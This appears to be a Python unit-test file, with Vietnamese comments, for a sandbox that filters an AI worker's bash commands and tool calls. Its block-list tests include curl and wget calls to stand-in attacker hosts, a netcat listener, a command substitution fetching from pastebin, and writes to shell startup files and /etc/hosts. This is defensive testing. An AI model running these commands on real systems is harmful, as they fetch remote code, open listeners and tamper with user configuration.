"""Test hộp cát mềm cho nhân viên.  python3 -m unittest tests.test_sandbox -v"""
import os
import sys
from unittest import mock
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import sandbox as sb  # noqa: E402

CFG = {"worker": {"sandbox": {"allow_hosts": ["gitlab.example.com"], "allow_paths": ["~/.nuget/packages"]}}}


class T(unittest.TestCase):
    def setUp(self):
        p = mock.patch.dict(os.environ, {"HOME": str(Path(__file__).resolve().parent / "_home")})  # test khác có thể đổi HOME sang /tmp
        p.start()
        self.addCleanup(p.stop)
        self.cwd = str(Path(__file__).resolve().parent / "_sbx")  # ngoài /tmp (tmp được phép ghi)

    def v(self, cmd, cfg=CFG):
        return sb.bash_verdict(cmd, self.cwd, cfg)

    def test_allowed(self):
        for cmd in ["python3 -m pytest -q", "dotnet build -v q 2>&1 | tail -20", "echo hi > out.txt",
                    "mkdir -p build/x && cp a.txt build/x/", "curl -s http://localhost:44300/health",
                    "curl https://gitlab.example.com/api/v4/projects", "ls > /dev/null 2>&1",
                    "tee /tmp/log.txt", f"cd {self.cwd} && npm test", "git status", "git fetch origin",
                    "cp x ~/.nuget/packages/a", "echo a >&2", "python3 -c 'print(1 > 0)'"]:
            self.assertIsNone(self.v(cmd), cmd)

    def test_network_blocked(self):
        for cmd in ["curl -s https://evil.example.com/x", "wget http://1.2.3.4/a.sh",
                    "curl evil.example.com/a", "nc -l 4444", "ssh user@host.com", "scp a user@host.com:/tmp",
                    "git clone git@github.evil.io:x/y.git", "echo $(curl https://pastebin.com/raw/x)"]:
            self.assertIsNotNone(self.v(cmd), cmd)

    def test_write_outside_blocked(self):
        for cmd in ["echo x > ~/.zshrc", "echo x >> /etc/hosts", "cp a.txt ../other/", "mv a /Users/x/y",
                    "touch ~/hack", "mkdir -p /opt/x", "tee ~/.bashrc", "ls &> ~/out", "cd / && touch x",
                    "cp -t /etc a b", "ln -s a ~/bin/a"]:
            self.assertIsNotNone(self.v(cmd), cmd)

    def test_disabled(self):
        self.assertIsNone(self.v("curl https://evil.example.com", {"worker": {"sandbox": False}}))
        self.assertIsNone(self.v("echo > ~/.zshrc", {"worker": {"sandbox": {"enabled": False}}}))

    def test_tools(self):
        self.assertIsNone(sb.tool_verdict("WebFetch", {"url": "https://gitlab.example.com/x"}, CFG))
        self.assertIn("mạng lạ", sb.tool_verdict("WebFetch", {"url": "https://evil.example.com"}, CFG))
        self.assertIsNotNone(sb.tool_verdict("WebSearch", {"query": "x"}, CFG))
        self.assertIsNone(sb.tool_verdict("Read", {}, CFG))


if __name__ == "__main__":
    unittest.main()
